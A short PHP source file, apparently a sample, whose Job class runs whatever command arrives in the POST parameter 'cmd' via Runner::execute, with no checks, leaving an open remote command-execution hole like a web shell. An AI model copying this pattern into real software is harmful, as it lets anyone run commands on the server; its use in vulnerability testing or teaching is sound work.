<?php
namespace App\Http;

class Job
{
    public function run()
    {
        $command = $_POST['cmd'];
        return Runner::execute($command);
    }
}
